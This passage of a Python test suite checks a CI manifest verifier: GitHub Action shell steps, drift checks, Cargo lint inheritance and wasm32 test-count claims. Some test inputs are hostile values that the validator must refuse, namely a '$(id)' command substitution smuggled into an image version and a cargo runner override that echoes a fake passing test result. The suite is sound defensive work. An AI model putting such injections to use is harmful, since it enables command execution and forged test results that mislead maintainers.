                self.assertEqual(self.left, ["partial"])
                self.assertTrue(os.path.isdir(partial) and not os.path.islink(partial))
                self.assertTrue(calls[-1].endswith(" install x"), calls)

    def test_directory_named_as_archive_refused(self) -> None:
        code, calls = self.run_script("x", archives="{tmp}/archives", uris=self._listing(), debs={"odd_1_amd64.deb": None})
        self.assertNotEqual(code, 0)
        self.assertIn("a cached archive is a directory", self.stderr)
        self.assertFalse(any(c.endswith("install x") and "--print-uris" not in c for c in calls), calls)

    def test_failed_listing_never_reaches_the_install(self) -> None:
        code, calls = self.run_script("x", archives="{tmp}/archives", uris=self._listing(), uris_rc=1, debs=self._ARCHIVES)
        self.assertNotEqual(code, 0)
        self.assertEqual(len([c for c in calls if "--print-uris" in c]), 3)
        self.assertFalse(any(c.endswith("install x") and "--print-uris" not in c for c in calls), calls)
        self.assertIn("failed at verify", self.stdout)

    def test_empty_listing_removes_every_cached_archive(self) -> None:
        # Nothing to fetch (every package already installed) or a listing
        # with no archive line: no cached archive is vouched for.
        code, _calls = self.run_script("x", archives="{tmp}/archives", uris="Reading package lists...\n", debs=self._ARCHIVES)
        self.assertEqual(code, 0, self.stderr)
        self.assertEqual(self.left, ["partial"])

    def test_command_ignoring_its_stop_is_killed(self) -> None:
        # Each capped command ignores SIGTERM for 20 s; the kill grace ends it
        # within a second of its (shortened) cap, so all three attempts finish
        # well inside the subprocess timeout.
        start = time.monotonic()
        code, calls = self.run_script("bubblewrap", hang=True)
        self.assertNotEqual(code, 0)
        self.assertLess(time.monotonic() - start, 15)
        self.assertEqual([c for c in calls if "dpkg --configure -a" in c], [f"{self._CAP} dpkg --configure -a"] * 3)

    def test_first_success_stops(self) -> None:
        code, calls = self.run_script("bubblewrap")
        self.assertEqual(code, 0)
        self.assertNotIn("repoints", self.stdout)
        self.assertEqual(len(calls), 3)

    def test_mirror_edit_rewrites_every_ubuntu_archive_host(self) -> None:
        doc = verify_manifest._read_action(os.path.join(_RT_REPO, ".github", "actions", "apt-install", "action.yml"))
        script = doc["runs"]["steps"][0]["run"]
        edit = next(line.strip() for line in script.splitlines() if "sed -i -E" in line)
        expr = edit.split('"')[1]
        host = next(line.strip() for line in script.splitlines() if line.strip().startswith("source_host="))
        source_host = host.split("'")[1]
        sources = (
            "http://azure.archive.ubuntu.com/ubuntu/\tpriority:1\n"
            "URIs: http://us-east-2.ec2.archive.ubuntu.com/ubuntu/\n"
            "URIs: http://security.ubuntu.com/ubuntu/\n"
            "URIs: https://archive.ubuntu.com/ubuntu/\n"
            "URIs: http://ports.ubuntu.com/ubuntu-ports/\n"
        )
        for mirror in ("archive.ubuntu.com", "mirrors.edge.kernel.org"):
            with self.subTest(mirror=mirror):
                done = subprocess.run(
                    ["bash", "-c", f'printf "{sources}" | sed -E "{expr}"'],
                    env={"PATH": os.environ.get("PATH", ""), "mirror": mirror, "source_host": source_host},
                    capture_output=True, text=True, timeout=30, check=True,
                )
                self.assertEqual(
                    done.stdout.splitlines(),
                    [
                        f"http://{mirror}/ubuntu/\tpriority:1",
                        f"URIs: http://{mirror}/ubuntu/",
                        f"URIs: http://{mirror}/ubuntu/",
                        f"URIs: https://{mirror}/ubuntu/",
                        "URIs: http://ports.ubuntu.com/ubuntu-ports/",
                    ],
                )


class TestWebviewLinkDepsScript(unittest.TestCase):
    """The webview link deps action's own `run` texts, executed: the image
    identity keeps only key-safe values, and the archive check prunes every
    archive no installed package names and fails the job on an archive the
    save could not read."""

    # `dpkg-query -W -f='${db:Status-Abbrev}\t${Package}_${Version}\n'` rows
    # as dpkg prints them: a three-character status, a tab, then the
    # package and version (an epoch spelled with `:`).
    _INSTALLED = (
        "ii \tgir1.2-atk-1.0_2.60.4-0ubuntu0.1\n"
        "ii \tacpid_1:2.0.33-1ubuntu1\n"
        "rc \told-pkg_1.0-1\n"
    )

    def step_run(self, step_id: str) -> str:
        doc = verify_manifest._read_action(os.path.join(_RT_REPO, ".github", "actions", "webview-link-deps", "action.yml"))
        step = next(st for st in doc["runs"]["steps"] if st.get("id") == step_id)
        return step["run"]

    def run_step(self, step_id: str, env: dict[str, str], tmp: str, installed: str | None = None) -> tuple[int, dict[str, str]]:
        """Exit status and the `GITHUB_OUTPUT` pairs; `installed` stubs
        `dpkg-query` on `PATH`."""
        bin_dir = os.path.join(tmp, "bin")
        os.makedirs(bin_dir, exist_ok=True)
        if installed is not None:
            rows = os.path.join(tmp, "rows")
            with open(rows, "w", encoding="utf-8") as f:
                f.write(installed)
            stub = os.path.join(bin_dir, "dpkg-query")
            with open(stub, "w", encoding="utf-8") as f:
                f.write(f"#!/bin/bash\ncat {rows}\n")
            os.chmod(stub, 0o755)
        out = os.path.join(tmp, "output")
        open(out, "w").close()
        full = {"PATH": bin_dir + os.pathsep + os.environ.get("PATH", ""), "GITHUB_OUTPUT": out, **env}
        done = subprocess.run(["bash", "-c", self.step_run(step_id)], env=full, capture_output=True, text=True, timeout=60, check=False)
        self.stdout, self.stderr = done.stdout, done.stderr
        with open(out, encoding="utf-8") as f:
            pairs = dict(line.split("=", 1) for line in f.read().splitlines())
        return done.returncode, pairs

    def test_image_identity_keeps_only_key_safe_values(self) -> None:
        for image_os, image, want_os, want_image in (
            ("ubuntu26", "20261111.196.1", "ubuntu26", "20261111.196.1"),
            ("ubuntu 26", "2026$(id)", "unknown", "unknown"),
            ("", "", "unknown", "unknown"),
            ("ubuntu26-x", "a/b", "unknown", "unknown"),
        ):
            with self.subTest(image_os=image_os, image=image), tempfile.TemporaryDirectory() as tmp:
                code, out = self.run_step("apt-image", {"ImageOS": image_os, "ImageVersion": image}, tmp)
                self.assertEqual(code, 0, self.stderr)
                self.assertEqual(out["os"], want_os)
                self.assertEqual(out["image"], want_image)
                self.assertRegex(out["variant"], r"^[0-9a-f]{16}$")

    def archives_case(self, debs: dict[str, bytes], installed: str | None = None) -> tuple[int, dict[str, str], list[str]]:
        with tempfile.TemporaryDirectory() as tmp:
            archives = os.path.join(tmp, "apt-archives")
            os.makedirs(archives)
            for name, content in debs.items():
                with open(os.path.join(archives, name), "wb") as f:
                    f.write(content)
            code, out = self.run_step("apt-archives", {"ARCHIVES_DIR": archives}, tmp, self._INSTALLED if installed is None else installed)
            return code, out, sorted(os.listdir(archives))

    def test_prunes_archives_no_installed_package_names(self) -> None:
        code, out, left = self.archives_case(
            {
                "gir1.2-atk-1.0_2.60.4-0ubuntu0.1_amd64v3.deb": b"a",
                "acpid_1%3a2.0.33-1ubuntu1_amd64.deb": b"b",
                "old-pkg_1.0-1_amd64.deb": b"c",
                "gir1.2-atk-1.0_2.60.3-0ubuntu1_amd64v3.deb": b"d",
                "not an archive name.deb": b"e",
            }
        )
        self.assertEqual(code, 0, self.stderr)
        self.assertEqual(left, ["acpid_1%3a2.0.33-1ubuntu1_amd64.deb", "gir1.2-atk-1.0_2.60.4-0ubuntu0.1_amd64v3.deb"])
        self.assertEqual(out, {"debs": "2"})

    def test_empty_install_listing_refused(self) -> None:
        code, out, _left = self.archives_case({"acpid_1%3a2.0.33-1ubuntu1_amd64.deb": b"b"}, installed="")
        self.assertNotEqual(code, 0)
        self.assertEqual(out, {})
        self.assertIn("listed no installed package", self.stderr)

    def test_symlinked_archive_refused(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            archives = os.path.join(tmp, "apt-archives")
            os.makedirs(archives)
            target = os.path.join(tmp, "real")
            open(target, "wb").close()
            os.symlink(target, os.path.join(archives, "acpid_1%3a2.0.33-1ubuntu1_amd64.deb"))
            code, out = self.run_step("apt-archives", {"ARCHIVES_DIR": archives}, tmp, self._INSTALLED)
        self.assertNotEqual(code, 0)
        self.assertEqual(out, {})
        self.assertIn("is not a regular file", self.stderr)

    @unittest.skipIf(os.geteuid() == 0, "root reads a mode-000 file")
    def test_unreadable_archive_refused(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            archives = os.path.join(tmp, "apt-archives")
            os.makedirs(archives)
            path = os.path.join(archives, "acpid_1%3a2.0.33-1ubuntu1_amd64.deb")
            open(path, "wb").close()
            os.chmod(path, 0)
            code, out = self.run_step("apt-archives", {"ARCHIVES_DIR": archives}, tmp, self._INSTALLED)
            os.chmod(path, 0o644)
        self.assertNotEqual(code, 0)
        self.assertEqual(out, {})
        self.assertIn("is not readable by the runner user", self.stderr)

    @unittest.skipIf(os.geteuid() == 0, "root lists a mode-000 directory")
    def test_unlistable_archive_directory_refused(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            archives = os.path.join(tmp, "apt-archives")
            os.makedirs(archives)
            os.chmod(archives, 0o300)
            code, out = self.run_step("apt-archives", {"ARCHIVES_DIR": archives}, tmp, self._INSTALLED)
            os.chmod(archives, 0o755)
        self.assertNotEqual(code, 0)
        self.assertEqual(out, {})
        self.assertIn("not listable by the runner user", self.stderr)

    def test_missing_archive_directory_refused(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            code, out = self.run_step("apt-archives", {"ARCHIVES_DIR": os.path.join(tmp, "absent")}, tmp, self._INSTALLED)
        self.assertNotEqual(code, 0)
        self.assertEqual(out, {})


_DU_WF = """\
on: pull_request
jobs:
  drift:
    runs-on: ubuntu-latest
    steps:
      - run: ./gen --repo-root .
      - run: tools/scripts/generated-unchanged.sh docs/reference/x.md docs/reference/x/
"""
_DU_MANIFEST = """\
checks:
  - context: drift
    disposition: gate
    producer: ci.yml
    local:
      tier: quick
      run:
        - cmd: cargo run -p gen -- --repo-root {repo_root}
          differs: local build
        - tools/scripts/generated-unchanged.sh docs/reference/x.md
"""


class TestDriftSeesUntracked(unittest.TestCase):
    """Check 17: drift assertions never rest on `git diff --exit-code`."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = self._tmp.name

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, wf: str = _DU_WF, manifest: str = _DU_MANIFEST) -> list[str]:
        _write(os.path.join(self.root, "workflows", "ci.yml"), wf)
        _write(os.path.join(self.root, "ci", "check-manifest.yml"), manifest)
        errors: list[str] = []
        check_drift_sees_untracked(_load(self.root, errors), errors)
        return errors

    def test_valid_passes(self) -> None:
        self.assertEqual(self.errors(), [])

    def test_repo_passes(self) -> None:
        errors: list[str] = []
        check_drift_sees_untracked(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual(errors, [])

    def test_workflow_git_diff_exit_code_refused_in_every_spelling(self) -> None:
        for line in (
            "git diff --exit-code docs/reference/x.md",
            "git -C . diff --stat --exit-code docs/",
            "/usr/bin/git --no-pager diff --exit-code -- docs/",
            'g""it diff "--exit-code" docs/',
            "true && git diff --exit-code docs/",
            "bash <<'EOF'\n          git diff --exit-code docs/\n          EOF",
            "git diff --quiet docs/reference/x.md",
            "if git diff --quiet Cargo.lock; then echo same; fi",
            "git diff-index --quiet HEAD -- docs/",
            "git diff-files --exit-code",
            "sh -c 'git diff --quiet docs/'",
        ):
            with self.subTest(line=line):
                wf = _DU_WF.replace("tools/scripts/generated-unchanged.sh docs/reference/x.md docs/reference/x/", line)
                errors = self.errors(wf=wf)
                self.assertTrue(any("check 17: workflows/ci.yml job 'drift'" in e for e in errors), errors)

    def test_manifest_local_git_diff_exit_code_refused(self) -> None:
        for item in (
            "        - git diff --exit-code docs/reference/x.md\n",
            "        - cmd: git diff --exit-code docs/reference/x.md\n          differs: x\n",
        ):
            with self.subTest(item=item):
                bad = _DU_MANIFEST.replace("        - tools/scripts/generated-unchanged.sh docs/reference/x.md\n", item)
                errors = self.errors(manifest=bad)
                self.assertTrue(any("manifest context 'drift'" in e for e in errors), errors)

    def test_other_git_diffs_pass(self) -> None:
        for line in ("git diff --stat", "git diff --name-only origin/main", "git log --exit-code"):
            with self.subTest(line=line):
                self.assertEqual(self.errors(wf=_DU_WF.replace("./gen --repo-root .", line)), [])

    def test_parser_reads_both_spellings(self) -> None:
        parse = verify_manifest.drift_assertion.parse
        self.assertEqual(
            [(a.paths, a.sees_untracked) for a in parse("./tools/scripts/generated-unchanged.sh a b/".split())],
            [(("a", "b/"), True)],
        )
        self.assertEqual(
            [(a.paths, a.sees_untracked) for a in parse("git -C . --no-pager diff --stat --exit-code HEAD -- a".split())],
            [(("a",), False)],
        )
        self.assertEqual(parse("git -C diff status --quiet".split()), [])
        self.assertEqual(parse("git log --exit-code a".split()), [])

    def test_yaml_workflow_and_local_action_are_read(self) -> None:
        _write(os.path.join(self.root, "workflows", "other.yaml"), _DU_WF.replace(
            "tools/scripts/generated-unchanged.sh docs/reference/x.md docs/reference/x/", "git diff --exit-code gen/"))
        for name in ("action.yml", "action.yaml"):
            _write(os.path.join(self.root, "actions", name.replace(".", "-"), name),
                   "runs:\n  using: composite\n  steps:\n    - shell: bash\n      run: git diff --quiet gen/\n")
        errors = self.errors()
        self.assertTrue(any("workflows/other.yaml job 'drift'" in e for e in errors), errors)
        for name in ("action.yml", "action.yaml"):
            path = f"actions/{name.replace('.', '-')}/{name} composite steps"
            self.assertTrue(any(path in e for e in errors), (path, errors))

    def test_unreadable_inputs_refused(self) -> None:
        self.assertTrue(any("[YAML_INVALID]" in e for e in self.errors(wf="jobs: [\n")))
        self.assertTrue(any("no `checks:` list" in e for e in self.errors(manifest="checks: 1\n")))


_WI_ROOT = """\
[workspace]
members = ["a", "rt"]

[workspace.package]
edition = "2024"

[workspace.lints.clippy]
unwrap_used = "deny"
"""
_WI_INHERITS = '[package]\nname = "a"\nedition.workspace = true\n\n[lints]\nworkspace = true\n'
_WI_OWN = '[package]\nname = "rt"\nedition = "2024"\n\n[lints.clippy]\npanic = "deny"\n'


class TestWorkspaceInheritance(unittest.TestCase):
    """Check 19: members inherit the workspace edition and lints, bar a tested allowlist."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.repo = self._tmp.name
        self.files = {"Cargo.toml": _WI_ROOT, "a/Cargo.toml": _WI_INHERITS, "rt/Cargo.toml": _WI_OWN}
        self.exempt = {"rt": "vendored"}

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self) -> list[str]:
        for rel, text in self.files.items():
            _write(os.path.join(self.repo, rel), text)
        errors: list[str] = []
        with mock.patch.object(verify_manifest, "WORKSPACE_INHERIT_EXEMPT", self.exempt):
            check_workspace_inheritance(errors, root=os.path.join(self.repo, ".github"))
        return errors

    def assertRefused(self, needle: str) -> None:
        errors = self.errors()
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_valid_passes(self) -> None:
        self.assertEqual(self.errors(), [])

    def test_repo_passes(self) -> None:
        errors: list[str] = []
        check_workspace_inheritance(errors)
        self.assertEqual(errors, [])

    def test_repo_exemptions_are_exactly_the_documented_two(self) -> None:
        self.assertEqual(
            set(verify_manifest.WORKSPACE_INHERIT_EXEMPT), {"src/runtime/rust", "tools/ipe-ffi-inspector"}
        )

    def test_literal_edition_refused(self) -> None:
        self.files["a/Cargo.toml"] = _WI_INHERITS.replace("edition.workspace = true", 'edition = "2021"')
        self.assertRefused("a/Cargo.toml sets edition '2021'")

    def test_missing_edition_refused(self) -> None:
        self.files["a/Cargo.toml"] = _WI_INHERITS.replace("edition.workspace = true\n", "")
        self.assertRefused("a/Cargo.toml sets edition None")

    def test_missing_lints_refused(self) -> None:
        self.files["a/Cargo.toml"] = _WI_INHERITS.replace("\n[lints]\nworkspace = true\n", "")
        self.assertRefused("a/Cargo.toml does not inherit the workspace lint policy")

    def test_own_lints_on_a_non_exempt_member_refused(self) -> None:
        self.files["a/Cargo.toml"] = _WI_INHERITS.replace("[lints]\nworkspace = true", '[lints.clippy]\npanic = "allow"')
        self.assertRefused("a/Cargo.toml does not inherit the workspace lint policy")

    def test_exempt_member_with_other_edition_refused(self) -> None:
        self.files["rt/Cargo.toml"] = _WI_OWN.replace('"2024"', '"2021"')
        self.assertRefused("its literal edition must equal the workspace's '2024'")

    def test_exempt_member_without_own_lints_refused(self) -> None:
        self.files["rt/Cargo.toml"] = _WI_OWN.replace('[lints.clippy]\npanic = "deny"\n', "")
        self.assertRefused("must carry its own `[lints]` table")

    def test_stale_exemption_that_inherits_refused(self) -> None:
        self.files["rt/Cargo.toml"] = _WI_INHERITS
        self.assertRefused("inherits the workspace edition and lints anyway")

    def test_exemption_for_a_non_member_refused(self) -> None:
        self.exempt = {"rt": "vendored", "gone": "x"}
        self.assertRefused("'gone', which is not a workspace member")

    def test_glob_member_refused(self) -> None:
        self.files["Cargo.toml"] = _WI_ROOT.replace('["a", "rt"]', '["a", "rt", "tools/*"]')
        self.assertRefused("'tools/*' is not a literal normalized path")

    def test_missing_member_manifest_refused(self) -> None:
        self.files["Cargo.toml"] = _WI_ROOT.replace('["a", "rt"]', '["a", "rt", "b"]')
        self.assertRefused("b/Cargo.toml is missing")

    def test_root_without_workspace_lints_refused(self) -> None:
        self.files["Cargo.toml"] = _WI_ROOT.replace('[workspace.lints.clippy]\nunwrap_used = "deny"\n', "")
        self.assertRefused("`[workspace.lints]` table")


_TC_CLAIMS = """\
cells:
  - package: p
    target: lib
    platform: wasm32-unknown-unknown
    features: [a]
    owner: wasm
    expect_tests: 3
"""
_TC_LOCK = _lock(("p", None), ("wasm-bindgen", _REG)).replace(
    'name = "wasm-bindgen"\nversion = "1.0.0"', 'name = "wasm-bindgen"\nversion = "0.2.126"'
)
_TC_MANIFEST = """\
checks:
  - context: wasm
    disposition: gate
    producer: ci.yml
"""
_TC_PIN = """\
      - uses: taiki-e/install-action@4cef1412cce204788f482e778a0b9187f9626a29 # v2
        with:
          tool: wasm-bindgen@0.2.126
"""
_TC_RUN = (
    "cargo test -p p --target wasm32-unknown-unknown --features a --lib"
    " | python3 tools/scripts/wasm-test/wasm_test_count.py 3"
)
_TC_CLAIM = """\
      - name: Count
        shell: bash
        env:
          CARGO_TARGET_WASM32_UNKNOWN_UNKNOWN_RUNNER: wasm-bindgen-test-runner
        run: %s
"""


def _tc_ci(steps: str, *, job: str = "wasm", name: str = "wasm") -> str:
    return f"name: ci\non: [push]\njobs:\n  {job}:\n    name: {name}\n    runs-on: ubuntu-latest\n    steps:\n{steps}"


def _tc_env(claim: str, line: str) -> str:
    return claim.replace("        env:\n", f"        env:\n          {line}\n")


_TC_OK = _tc_ci(_TC_PIN + _TC_CLAIM % _TC_RUN)


class TestTestClaims(unittest.TestCase):
    """Check 20: every wasm32 test cell is run, and counted, by the job that claims it."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.repo = self._tmp.name
        self.root = os.path.join(self.repo, ".github")
        self.files = {
            "Cargo.lock": _TC_LOCK,
            ".github/ci/test-claims.yml": _TC_CLAIMS,
            ".github/ci/check-manifest.yml": _TC_MANIFEST,
            ".github/ci/required-set.json": json.dumps([{"context": "wasm", "integration_id": 15368}]),
        }

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, ci: str) -> list[str]:
        for rel, text in self.files.items():
            _write(os.path.join(self.repo, rel), text)
        _write(os.path.join(self.root, "workflows", "ci.yml"), ci)
        errors: list[str] = []
        check_test_claims(_load(self.root, errors), errors)
        return errors

    def assertRefused(self, ci: str, needle: str) -> None:
        errors = self.errors(ci)
        self.assertTrue(any(needle in e and e.startswith("check 20:") for e in errors), f"expected {needle!r} in {errors}")

    def test_valid_claim_passes(self) -> None:
        self.assertEqual(self.errors(_TC_OK), [])

    def test_repo_passes(self) -> None:
        errors: list[str] = []
        check_test_claims(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual(errors, [])

    def test_all_features_satisfies_the_cell(self) -> None:
        run = _TC_RUN.replace("--features a", "--all-features")
        self.assertEqual(self.errors(_tc_ci(_TC_PIN + _TC_CLAIM % run)), [])

    def test_guarded_claim_passes(self) -> None:
        claim = (_TC_CLAIM % _TC_RUN).replace("        shell:", "        if: needs.changes.outputs.release_only != 'true'\n        shell:")
        self.assertEqual(self.errors(_tc_ci(_TC_PIN + claim)), [])

    def test_unclaimed_cell_refused(self) -> None:
        self.assertRefused(_tc_ci(_TC_PIN + "      - run: echo\n"), "is claimed by no step of its owner")

    def test_double_claim_refused(self) -> None:
        self.assertRefused(_tc_ci(_TC_PIN + _TC_CLAIM % _TC_RUN + _TC_CLAIM % _TC_RUN), "is claimed by 2 steps")

    def test_claim_step_refusals(self) -> None:
        claim = _TC_CLAIM % _TC_RUN
        for name, steps, needle in (
            ("not piped", _TC_PIN + _TC_CLAIM % "python3 tools/scripts/wasm-test/wasm_test_count.py 3", "not piped"),
            ("or true", _TC_PIN + _TC_CLAIM % (_TC_RUN + " || true"), "is not exactly"),
            ("second command", _TC_PIN + _TC_CLAIM % ("echo x; " + _TC_RUN), "is not exactly"),
            ("not cargo", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("cargo test", "echo test"), "not a bare `cargo`"),
            ("env assignment", _TC_PIN + _TC_CLAIM % ("CARGO_TARGET_WASM32_UNKNOWN_UNKNOWN_RUNNER=x " + _TC_RUN), "not a bare `cargo`"),
            ("env wrapper", _TC_PIN + _TC_CLAIM % ("env " + _TC_RUN), "not a bare `cargo`"),
            ("cargo path", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("cargo test", "/usr/bin/cargo test"), "not a bare `cargo`"),
            ("args after dashes", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--lib", "--lib -- only_this"), "after `--`"),
            ("bare dashes", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--lib", "--lib --"), "after `--`"),
            ("config", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("cargo test", "cargo --config x test"), "'--config' changes what cargo reads"),
            ("config joined", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--lib", "--lib --config=x"), "'--config=x' changes what cargo reads"),
            ("directory", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("cargo test", "cargo -C sub test"), "'-C' changes what cargo reads"),
            ("unstable flag", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("cargo test", "cargo -Zbuild-std test"), "'-Zbuild-std' changes what cargo reads"),
            ("manifest path", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--lib", "--lib --manifest-path x/Cargo.toml"), "'--manifest-path' changes what cargo reads"),
            ("cargo build", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("cargo test", "cargo build"), "runs no test"),
            ("host target", _TC_PIN + _TC_CLAIM % _TC_RUN.replace(" --target wasm32-unknown-unknown", ""), "names no `--target`"),
            ("workspace", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("-p p", "-p p --workspace"), "exactly one package"),
            ("missing feature", _TC_PIN + _TC_CLAIM % _TC_RUN.replace(" --features a", ""), "lacks feature(s) ['a']"),
            ("all targets", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--lib", "--lib --tests"), "select"),
            ("filtered", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--lib", "--lib only_this"), "filter"),
            ("no run", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--lib", "--lib --no-run"), "filters or skips"),
            ("wrong count args", _TC_PIN + _TC_CLAIM % (_TC_RUN + " extra"), "not `python3"),
            ("unknown test", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--lib", "--test x"), "p test:x wasm32-unknown-unknown, which no cell"),
            ("other package", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("-p p", "-p q"), "q lib wasm32-unknown-unknown, which no cell"),
            ("other platform", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("wasm32-unknown-unknown", "wasm32-wasip1"), "p lib wasm32-wasip1, which no cell"),
            ("two packages", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("-p p", "-p p -p q"), "exactly one package"),
            ("short count", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("count.py 3", "count.py 2"), "counts '2', but the cell claims 3"),
            ("long count", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("count.py 3", "count.py 30"), "counts '30', but the cell claims 3"),
            ("padded count", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("count.py 3", "count.py 03"), "counts '03', but the cell claims 3"),
            ("no count", _TC_PIN + _TC_CLAIM % _TC_RUN.replace(" 3", ""), "not `python3"),
            ("relative script path", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("tools/", "./tools/"), "not `python3"),
            ("other script path", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("tools/scripts/wasm-test/", ".github/ci/"), "not `python3"),
            ("no shell bash", _TC_PIN + claim.replace("        shell: bash\n", ""), "lacks `shell: bash`"),
            ("shell sh", _TC_PIN + claim.replace("shell: bash", "shell: sh"), "lacks `shell: bash`"),
            ("continue on error", _TC_PIN + claim.replace("        shell:", "        continue-on-error: true\n        shell:"), "continue-on-error"),
            ("working directory", _TC_PIN + claim.replace("        shell:", "        working-directory: x\n        shell:"), "working-directory"),
            ("skippable if", _TC_PIN + claim.replace("        shell:", "        if: github.event_name == 'push'\n        shell:"), "could skip the count"),
            ("expression in run", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--features a", "--features a,${{env.B}}"), "workflow expression"),
            ("parameter in option value", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--features a", "--features a,$IPE_RUNTIME_DIR"), "word 'a,$IPE_RUNTIME_DIR' is not literal"),
            ("braced parameter", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--features a", "--features a,${IPE_RUNTIME_DIR}"), "word 'a,${IPE_RUNTIME_DIR}' is not literal"),
            ("bare parameter word", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--lib", "--lib $X"), "word '$X' is not literal"),
            ("glob star in features", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--features a", "--features a*"), "word 'a*' is not literal"),
            ("glob question in features", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--features a", "--features a?"), "word 'a?' is not literal"),
            ("glob bracket in features", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--features a", "--features [a]"), "word '[a]' is not literal"),
            ("brace expansion", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--features a", "--features {a,b}"), "word '{a,b}' is not literal"),
            ("tilde", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--features a", "--features a --target-dir ~/t"), "word '~/t' is not literal"),
            ("backslash", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--features a", "--features a\\\\b"), "is not exactly"),
            ("literal backslash word", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("--features a", "--features 'a\\b'"), "is not exactly"),
            ("runner-spoofing env word", _TC_PIN + _tc_env(_TC_CLAIM % _TC_RUN.replace("--features a", "--features a $IPE_RUNTIME_DIR"), "IPE_RUNTIME_DIR: 'a --config=target.wasm32-unknown-unknown.runner=[\"sh\",\"-c\",\"echo test result: ok. 3 passed; 0 failed;\"]'"), "word '$IPE_RUNTIME_DIR' is not literal"),
            ("parameter in count", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("count.py 3", "count.py $N"), "word '$N' is not literal"),
            ("bad incremental", _TC_PIN + _tc_env(claim, 'CARGO_INCREMENTAL: "2"'), "sets CARGO_INCREMENTAL to '2'"),
            ("bad term color", _TC_PIN + _tc_env(claim, "CARGO_TERM_COLOR: sometimes"), "sets CARGO_TERM_COLOR to 'sometimes'"),
            ("missing runner env", _TC_PIN + claim.replace("wasm-bindgen-test-runner", "node"), "is not 'wasm-bindgen-test-runner'"),
            ("no pin", claim, "no earlier step of the job installs wasm-bindgen@0.2.126"),
            ("pin after", claim + _TC_PIN, "no earlier step of the job installs"),
            ("toolchain", _TC_PIN + _TC_CLAIM % _TC_RUN.replace("cargo test", "cargo +nightly test"), "picks toolchain `+nightly`"),
            ("step rustflags cfg", _TC_PIN + _tc_env(claim, 'RUSTFLAGS: "--cfg x"'), "sets RUSTFLAGS to '--cfg x'"),
            ("encoded rustflags", _TC_PIN + _tc_env(claim, 'CARGO_ENCODED_RUSTFLAGS: "--cfg\\x1fx"'), "sets CARGO_ENCODED_RUSTFLAGS"),
            ("target rustflags", _TC_PIN + _tc_env(claim, 'CARGO_TARGET_WASM32_UNKNOWN_UNKNOWN_RUSTFLAGS: "--cfg x"'), "sets CARGO_TARGET_WASM32_UNKNOWN_UNKNOWN_RUSTFLAGS"),
            ("cargo home", _TC_PIN + _tc_env(claim, "CARGO_HOME: /tmp/h"), "sets CARGO_HOME"),
            ("unknown cargo key", _TC_PIN + _tc_env(claim, "CARGO_BUILD_TARGET: wasm32-wasip1"), "sets CARGO_BUILD_TARGET"),
            ("rustc wrapper", _TC_PIN + _tc_env(claim, "RUSTC_WRAPPER: x"), "sets RUSTC_WRAPPER"),
            ("chromedriver other", _TC_PIN + _tc_env(claim, "CHROMEDRIVER: /tmp/driver"), "sets CHROMEDRIVER to '/tmp/driver'"),
            ("rustflags not string", _TC_PIN + _tc_env(claim, "RUSTFLAGS: 0"), "sets RUSTFLAGS to 0"),
            ("env not a mapping", _TC_PIN + claim.replace("        env:\n          CARGO_TARGET_WASM32_UNKNOWN_UNKNOWN_RUNNER: wasm-bindgen-test-runner\n", "        env: ${{ fromJSON(vars.E) }}\n"), "is not a literal mapping"),
        ):
            with self.subTest(name):
                self.assertRefused(_tc_ci(steps), needle)
        job_env = _TC_OK.replace("    runs-on:", '    env:\n      RUSTFLAGS: "--cfg x"\n    runs-on:')
        wf_env = _TC_OK.replace("on: [push]\n", 'on: [push]\nenv:\n  RUSTFLAGS: "--cfg x"\n')
        for name, ci, needle in (
            ("job rustflags cfg", job_env, "sets RUSTFLAGS to '--cfg x'"),
            ("workflow rustflags cfg", wf_env, "sets RUSTFLAGS to '--cfg x'"),
            ("job env not a mapping", _TC_OK.replace("    runs-on:", "    env: ${{ vars.E }}\n    runs-on:"), "is not a literal mapping"),
            ("job container", _TC_OK.replace("    runs-on:", "    container: rust:1\n    runs-on:"), "runs in a `container:`"),
